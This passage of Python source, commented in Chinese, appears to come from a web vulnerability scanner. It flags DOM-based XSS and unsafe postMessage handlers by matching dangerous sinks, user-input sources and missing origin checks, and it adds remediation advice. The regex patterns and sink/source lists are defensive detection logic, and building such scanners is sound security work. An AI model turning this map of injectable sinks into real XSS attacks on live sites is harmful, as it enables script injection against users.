                return None
            _seen = getattr(self, "_dom_checked", None)
            if _seen is None:
                _seen = set()
                self._dom_checked = _seen
            _key = str(url or "")
            if not _key or _key in _seen:
                return None
            _seen.add(_key)
            if not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
                return None
            try:
                _ct = str((normal_resp[2] or {}).get("Content-Type", "") or "")
            except Exception:  # noqa: BLE001 - XSS 探测容错：单请求异常跳过该 payload，不中断判据
                _ct = ""
            _html = str(normal_resp[1] or "")
            if _ct and "html" not in _ct.lower():
                return None          # 非 HTML 响应不做 DOM 分析
            # 2026-10-21：不再用「绝对长度」一刀切 —— DOM 注入页可以短到百来字节
            # （典型 `<html><body><script>...location.hash...</script></body></html>`）。
            # 仅当正文既短、又不像完整 HTML 文档（无 doctype/<html> 骨架）时才跳过。
            if len(_html) < 200 and not _looks_like_html_document(_html):
                return None          # 太短且非完整 HTML 文档，不做 DOM 分析
            hits = await self.detect_dom_xss(url, _html, None)
        except Exception as exc:  # noqa: BLE001 - XSS 探测容错：单请求异常跳过该 payload，不中断判据
            logger.debug(f"suppressed exception (engine audit): {exc}")
            return None
        if not hits:
            return None
        # 只取第一条：同一页面命中的多个"静态特征"本质是同一个根因，避免刷屏。
        f = dict(hits[0])
        f["parameter"] = ""
        f["severity"] = "Medium"
        f["confidence"] = "low"
        f["evidence"] = (
            f"{f.get('evidence', '')}（**静态特征**：页面 JS 中存在危险 sink 与用户输入流的"
            f"组合迹象；未经浏览器验证，需人工复核是否真能被外部输入触发）"
        )
        f["remediation"] = (
            "① 不要把 location/hash/Storage 等可控来源直接写入 innerHTML / document.write / eval；"
            "② 需要富文本时使用白名单净化（DOMPurify）；③ 用 Trusted Types + CSP 从平台侧封堵 DOM sink。"
        )
        return f

    # ---------------- postMessage 漏洞组合判据 ----------------
    # 见 docs/records/incidents/2026-09-17-postmessage-zero-coverage.md —— 补齐前全项目 `postMessage`/`onmessage` 搜索 **0 命中**；判据为**三连、缺一不报**（监听 + 无 origin 校验 + 数据流入危险 sink）：单有消息监听不是漏洞，很多站点合法使用。
    _MSG_LISTEN_RE = re.compile(
        r"addEventListener\s*\(\s*['\"]message['\"]|\.onmessage\s*=", re.I
    )
    #: 见 docs/records/incidents/2026-09-17-postmessage-zero-coverage.md —— origin 校验三种形态缺一即漏判：① `e.origin.indexOf('...')`（属性访问，初版正则漏的就是它）② `e.origin === '...'` / `!==` ③ `'...' === e.origin`。不限定变量名（`evt.origin` 写法各异），但要求 `origin` 后**紧跟** `.方法` 或比较符 —— 否则 `location.origin`（读值、非校验）会被误判成"已校验"。
    _ORIGIN_CHECK_RE = re.compile(
        r"origin\s*\.\s*(?:indexOf|includes|startsWith|test|match|search)"
        r"|origin\s*(?:===?|!==?)"
        r"|(?:===?|!==?)\s*['\"]https?://",
        re.I,
    )
    _MSG_SINK_RE = re.compile(
        r"innerHTML|outerHTML|document\.write|eval\s*\(|insertAdjacentHTML|"
        r"location\s*=|\.src\s*=",
        re.I,
    )

    def _has_unsafe_postmessage(self, js_code: str) -> bool:
        """postMessage 是否构成可利用缺陷（三连判定，缺一不报）。

        ① 存在 message 事件监听；
        ② **看不到任何 `event.origin` 校验**（有校验 → 视为安全实现，不报）；
        ③ `event.data` 能流入危险 sink（innerHTML / document.write / eval /
           insertAdjacentHTML / location 赋值 / .src 赋值）。

        为什么必须组合判定：仅凭 `addEventListener('message', ...)` 报关，
        会把大量**合法**跨窗口通信误报成漏洞 —— 这是这类检测最主要的误报源。
        静态分析仍无法证明"攻击者一定能触达该窗口"，故本项只作线索，
        由 `_maybe_dom_xss` 统一降级为 Medium + confidence=low 并注明需人工复核。
        """
        if not self._MSG_LISTEN_RE.search(js_code):
            return False
        if self._ORIGIN_CHECK_RE.search(js_code):
            return False
        return bool(self._MSG_SINK_RE.search(js_code))

    async def detect_dom_xss(
        self,
        url: str,
        html_content: str,
        session
    ) -> List[Dict]:
        url = str(url or "").strip()
        findings = []
        if not html_content:
            return findings

        js_code = self._extract_js_from_html(html_content)
        if not js_code:
            return findings

        for pattern in self.DOM_XSS_PATTERNS:
            matches = re.findall(pattern, js_code, re.I)
            if matches:
                findings.append({
                    'url': url,
                    # 2026-10-21：type 追加 `dom_xss` 机器可读标记 —— 对账脚本
                    # scripts/detect_regression.py:137-143 的 domxss 同义表只认 dom_xss，
                    # 原「XSS-DOM型」双向子串零交集 ⇒ 正确检出仍被记 FN（与
                    # tests/test_finding_type_alignment.py 记录的 2026-10-20 同类错配）。
                    'type': 'XSS-DOM型(dom_xss)',
                    'engine_confidence': '中',
                    'evidence': f"检测到 DOM XSS 特征: {pattern}",
                    'matches': matches[:3],
                    'severity': 'High',
                    'suggestion': '建议手动审查 JS 代码中用户输入的使用方式'
                })

        # 见 docs/records/incidents/2026-09-17-postmessage-zero-coverage.md —— 三连判定（有监听 + 无 origin 校验 + 数据流入危险 sink）**缺一不报**：仅凭"存在 message 监听"报关会把大量合法跨窗口通信误报成漏洞。
        if self._has_unsafe_postmessage(js_code):
            findings.append({
                'url': url,
                'type': 'XSS-DOM型(postMessage未校验origin|dom_xss)',
                'engine_confidence': '中',
                'evidence': (
                    "存在 message 事件监听，且未见 event.origin 校验，"
                    "事件数据可流入 innerHTML/document.write/eval 等危险 sink"
                ),
                'severity': 'High',
                'suggestion': (
                    '在 message 处理函数中校验 event.origin 白名单，'
                    '并避免把 event.data 直接写入 HTML 或交给 eval'
                ),
            })

        dangerous_funcs = [
            'eval', 'setTimeout', 'setInterval', 'Function',
            'document.write', 'document.writeln', 'innerHTML',
            'outerHTML', 'insertAdjacentHTML', 'appendChild',
            'createElement'
        ]
        for func in dangerous_funcs:
            if func in js_code:
                if self._has_user_input_flow(js_code, func):
                    findings.append({
                        'url': url,
                        'type': f'XSS-DOM型({func})/dom_xss',
                        'engine_confidence': '高',
                        'evidence': f"危险函数 {func}() 可能接收用户输入",
                        'severity': 'High'
                    })

        return findings

    def _extract_js_from_html(self, html: str) -> str:
        js_parts = []
        script_pattern = r'<script[^>]*>(.*?)</script>'
        matches = re.findall(script_pattern, html, re.DOTALL | re.I)
        js_parts.extend(matches)

        event_pattern = r'on[a-z]+\s*=\s*["\']([^"\']+)["\']'
        matches = re.findall(event_pattern, html, re.I)
        js_parts.extend(matches)

        pseudo_pattern = r'javascript:([^"\'\s>]+)'
        matches = re.findall(pseudo_pattern, html, re.I)
        js_parts.extend(matches)

        return ' '.join(js_parts)

    def _has_user_input_flow(self, js_code: str, func: str) -> bool:
        func_calls = re.findall(rf'{func}\s*\(([^)]*)\)', js_code, re.I)
        user_input_sources = [
            r'location\.', r'document\.URL', r'document\.documentURI',
            r'location\.hash', r'location\.search', r'location\.pathname',
            r'window\.name', r'document\.referrer', r'document\.cookie',
            r'localStorage\.', r'sessionStorage\.',
            r'getElementById', r'getElementsBy', r'querySelector',
            r'\.value', r'\.innerHTML', r'\.outerHTML',
            r'\.textContent', r'\.innerText',
        ]
        for call in func_calls:
            for source in user_input_sources:
                if re.search(source, call, re.I):
                    return True
        return False


def _handler_in_tag_position(text_lower: str, word: str) -> bool:
    """`word + '='` 是否出现在某个 HTML 标签的属性位（`<` 之后、`>` 之前）。

    与 `_locate_reflection_context` 的 attr 判据同构：取命中位置之前的最后一个
    `<` 与 `>`，只有 `<` 更靠后（说明还在标签内部）才算属性位。找不到 `<`
    一律不算——纯文本节点里的 `onerror=` 不会执行。
    """
    needle = word + '='
    start = 0
    while True:
        idx = text_lower.find(needle, start)
        if idx < 0:
            return False
        lt = text_lower.rfind('<', 0, idx)
        gt = text_lower.rfind('>', 0, idx)
        if lt >= 0 and lt > gt:
            return True
        start = idx + 1
